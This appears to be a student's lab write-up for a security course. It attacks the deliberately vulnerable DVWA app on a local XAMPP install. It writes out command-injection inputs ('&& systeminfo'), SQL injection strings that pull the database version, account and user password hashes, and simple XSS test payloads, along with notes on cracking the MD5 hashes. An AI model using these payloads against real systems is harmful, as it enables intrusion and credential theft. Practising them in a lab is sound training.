_XAMPP DVWA Guide for future ref: https://www.youtube.com/watch?v=Yzksa_WjnY0_

### Of course, you could figure how to auto start applications XAMPP at start ...
![image](https://github.com/rune-seregina/sec-250/assets/143445394/6dca4fb1-6e54-4ede-a4a7-93189fffe366)

### Refresh webpage, re-check Setup/Reset DB → The ‘allow_url_include’ = Enabled, All systems go!
![image](https://github.com/rune-seregina/sec-250/assets/143445394/80d2bd71-7edc-4125-a088-a3665b77377d)

### To test it out, use it the way it was designed: enter your host machine IP address & click Submit.
![image](https://github.com/rune-seregina/sec-250/assets/143445394/b3df4760-f240-461b-b164-1871b3210b6f)

### YOUR_IP && hostname
![image](https://github.com/rune-seregina/sec-250/assets/143445394/0dbbf2d5-eb47-45b6-8004-6216833a3f8a)

### YOUR_IP && dir
![image](https://github.com/rune-seregina/sec-250/assets/143445394/6d39b0b7-b4c5-4caa-9e96-5bc6d2991e5d)

### YOUR_IP && systeminfo
![image](https://github.com/rune-seregina/sec-250/assets/143445394/cd52a326-89ff-44dd-b8cd-6e47873ca28c)

### Find the MAC address of your playground.
![image](https://github.com/rune-seregina/sec-250/assets/143445394/f5feca71-949a-45d1-b2b8-f32bc1eac9d3)

### Find the original install time & date.
![image](https://github.com/rune-seregina/sec-250/assets/143445394/011a8322-3ea2-4f8c-9427-befbe5741281)

### Find BIOS version.
![image](https://github.com/rune-seregina/sec-250/assets/143445394/95dd1b01-33a8-4dd8-baac-5b21c9c96611)

### ' or 1=1#
![image](https://github.com/rune-seregina/sec-250/assets/143445394/2958cba7-8b91-4c2d-ab3a-4ca9db904e3f)

### ' or 0=0 union select null, version() # --> we should see the database version running our DVWA Snip that!
![image](https://github.com/rune-seregina/sec-250/assets/143445394/51857f33-e2a6-4e7e-b784-d2d7a1f1c870)

### ' or 0=0 union select null, user() # --> what’s account is DVWA running under?
![image](https://github.com/rune-seregina/sec-250/assets/143445394/6ac52d30-022b-49bf-b11c-3ad081f4e2e1)

### ' and 1=0 union select null, concat(first_name,0x0a,last_name,0x0a,user,0x0a,password) from users #
![image](https://github.com/rune-seregina/sec-250/assets/143445394/4581b8e9-2df4-4375-8d98-35df03c6aea7)

### Get a screenshot of the decrypted passwords
![image](https://github.com/rune-seregina/sec-250/assets/143445394/8b557216-857f-4e56-9958-4eaee8307660)

### Challenge question because you want to dig deeper ... What type of ChecksumHash algorithm are those passwords? (Hint: we just covered checksum hashes!)
This is an MD5 checksum algorithm as characterized by the 128-bit (32 digit) length of the message digest, and the ability of the hash cracker to identify the algorithm as MD5.

### Test for basic XSS vulnerability by entering the string: <b>hi</b>
![image](https://github.com/rune-seregina/sec-250/assets/143445394/ad17d4de-0b76-4202-9bf0-b419815f3c15)

### Try an attack more interesting like a pop-up message by entering: <script>alert(“attack”);</script>
![image](https://github.com/rune-seregina/sec-250/assets/143445394/977dfe2e-90c3-4ac7-b56d-1abb08264417)









